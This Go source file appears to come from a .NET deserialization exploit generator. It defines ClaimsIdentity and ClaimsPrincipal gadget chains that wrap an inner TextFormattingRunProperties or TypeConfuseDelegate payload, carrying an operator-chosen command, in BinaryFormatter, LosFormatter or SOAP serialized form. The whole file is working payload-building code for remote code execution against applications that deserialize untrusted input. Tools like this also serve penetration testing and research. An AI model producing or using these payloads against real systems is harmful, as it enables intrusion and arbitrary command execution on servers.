package gadget

import (
	"encoding/base64"
	"fmt"

	"g0serial/internal/escape"
	"g0serial/internal/model"
	"g0serial/internal/nrbf"
	"g0serial/internal/spec"
)

func init() {
	Register(&ClaimsIdentity{})
	Register(&ClaimsPrincipal{})
}

const soapEnvelope = `<SOAP-ENV:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:SOAP-ENC="http://schemas.xmlsoap.org/soap/encoding/" xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/" xmlns:clr="http://schemas.microsoft.com/soap/encoding/clr/1.0" SOAP-ENV:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
<SOAP-ENV:Body>
%s
</SOAP-ENV:Body>
</SOAP-ENV:Envelope>
`

const soapClaimsBody = `<a1:%s id="ref-1" xmlns:a1="http://schemas.microsoft.com/clr/ns/System.Security.Claims">
<%s id="ref-5">%s</%s>
</a1:%s>`

// payload interior
func innerBF(name string, cmd spec.Command, opts spec.Options) ([]byte, error) {
	g, err := MustGet(name)
	if err != nil {
		return nil, err
	}
	node, err := g.Build(spec.FormatterBinaryFormatter, cmd, opts)
	if err != nil {
		return nil, err
	}
	return nrbf.Encode(node)
}

// montar
func buildClaims(className, fieldName string, inner []byte, formatter string, opts spec.Options) (model.Node, error) {
	b64 := base64.StdEncoding.EncodeToString(inner)

	switch formatter {
	case spec.FormatterBinaryFormatter, spec.FormatterLosFormatter:
		w := nrbf.NewRaw()
		w.Header()
		w.SystemClassWithMembersAndTypes(1, className,
			[]string{fieldName}, []byte{1}, [][]byte{nil})
		w.String(5, b64)
		return w.Bytes(), nil

	case spec.FormatterSoapFormatter:
		body := fmt.Sprintf(soapClaimsBody, className, fieldName, b64, fieldName, className)
		payload := fmt.Sprintf(soapEnvelope, body)
		if opts.Minify {
			payload = escape.MinifyXML(payload)
		}
		return model.Raw(payload), nil

	default:
		return nil, fmt.Errorf("claims gadget does not support formatter %q", formatter)
	}
}

// tfrp dentro
type ClaimsIdentity struct{}

func (*ClaimsIdentity) Name() string { return "ClaimsIdentity" }

func (*ClaimsIdentity) SupportedFormatters() []string {
	return []string{spec.FormatterBinaryFormatter, spec.FormatterLosFormatter, spec.FormatterSoapFormatter}
}

func (g *ClaimsIdentity) Build(formatter string, cmd spec.Command, opts spec.Options) (model.Node, error) {
	inner, err := innerBF("TextFormattingRunProperties", cmd, opts)
	if err != nil {
		return nil, err
	}
	return buildClaims("System.Security.Claims.ClaimsIdentity", "m_serializedClaims", inner, formatter, opts)
}

// tcd dentro
type ClaimsPrincipal struct{}

func (*ClaimsPrincipal) Name() string { return "ClaimsPrincipal" }

func (*ClaimsPrincipal) SupportedFormatters() []string {
	return []string{spec.FormatterBinaryFormatter, spec.FormatterLosFormatter, spec.FormatterSoapFormatter}
}

func (g *ClaimsPrincipal) Build(formatter string, cmd spec.Command, opts spec.Options) (model.Node, error) {
	inner, err := innerBF("TypeConfuseDelegate", cmd, opts)
	if err != nil {
		return nil, err
	}
	return buildClaims("System.Security.Claims.ClaimsPrincipal", "m_serializedClaimsIdentities", inner, formatter, opts)
}
